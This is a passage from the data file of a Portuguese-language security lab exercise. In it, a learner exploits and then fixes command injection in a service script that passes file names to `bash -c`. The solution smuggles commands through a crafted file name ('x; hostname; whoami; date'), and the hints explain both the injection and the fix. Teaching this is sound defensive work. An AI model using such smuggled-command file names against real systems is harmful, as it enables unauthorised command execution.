          "grep -qx 'User=loja' /etc/systemd/system/loja-fila.service && [ \"$(stat -c %U /opt/loja/fila.sh)\" = root ] && ! runuser -u loja -- test -w /opt/loja/fila.sh",
        hint: "A correção é no roteiro. A conta com pouco poder é uma proteção que já funcionava: deixe como estava.",
      },
      {
        name: "Os arquivos do teste saíram, e o pedido de verdade ficou",
        check:
          "cd /srv/loja && [ \"$(find entrada feitos -mindepth 1 | sed 's|.*/||')\" = pedido-101.txt ] && [ \"$(cat */pedido-101.txt)\" = '2 cafes' ]",
        hint: "O serviço moveu o seu arquivo para `/srv/loja/feitos`. Apague com o nome entre aspas simples, e com `sudo`, porque a pasta é da conta `loja`.",
      },
    ],
    solution: [
      "cat /opt/loja/fila.sh",
      "touch '/srv/loja/entrada/x; hostname; whoami; date'",
      "sudo systemctl start loja-fila",
      "tail -4 /var/log/loja/fila.log > ~/prova.txt",
      "cat ~/prova.txt",
      'sudo sed -i \'s/bash -c "echo recebido: $nome"/echo "recebido: $nome"/\' /opt/loja/fila.sh',
      "touch '/srv/loja/entrada/x; hostname; whoami; date'",
      "sudo systemctl start loja-fila",
      "tail -1 /var/log/loja/fila.log",
      "sudo rm '/srv/loja/feitos/x; hostname; whoami; date'",
    ],
    hints: [
      "Leia o roteiro e siga a variável `nome`. Em que linha ela sai de uma variável e entra num texto que outro programa vai interpretar?",
      "O ponto e vírgula separa comandos. Um arquivo chamado `x; hostname` faz aquela linha virar dois comandos.",
      'Para corrigir, tire o `bash -c`: `echo "recebido: $nome" >> /var/log/loja/fila.log`. Depois repita o mesmo teste.',
    ],
    explain:
      "A linha `loja` na prova mostra o limite do estrago: quem mandou o pedido ganhou o poder da conta do serviço, e não o do root. Isso não veio da sorte, veio do `User=loja`. A regra de detecção já está no log: toda linha de `fila.log` deveria começar com `recebido:`. A que não começa é um comando falando. O limite dela é o nome com quebra de linha, que ocupa duas linhas do log e pode imitar um pedido. No fim do dia, restaure a cópia do laboratório.",
  },
  recap: [
    "Hipótese tem condições e diz o que a derruba. Confira a versão no disco e na resposta do serviço.",
    "Prova de conceito se lê inteira: com quem fala, o que muda, o que esconde.",
    "Sem sessão não quer dizer sem falha. O comando pode ter rodado e o canal ter sido barrado.",
    "Máquina, conta e hora provam a execução. O comando seguinte já é excesso.",
    "Procure o seu rastro: interpretador filho do serviço, saída incomum, erro no log, arquivo novo.",
    "Corrigir é tirar a confiança do dado. Repita o mesmo teste, varie e confira a função normal.",
  ],
};
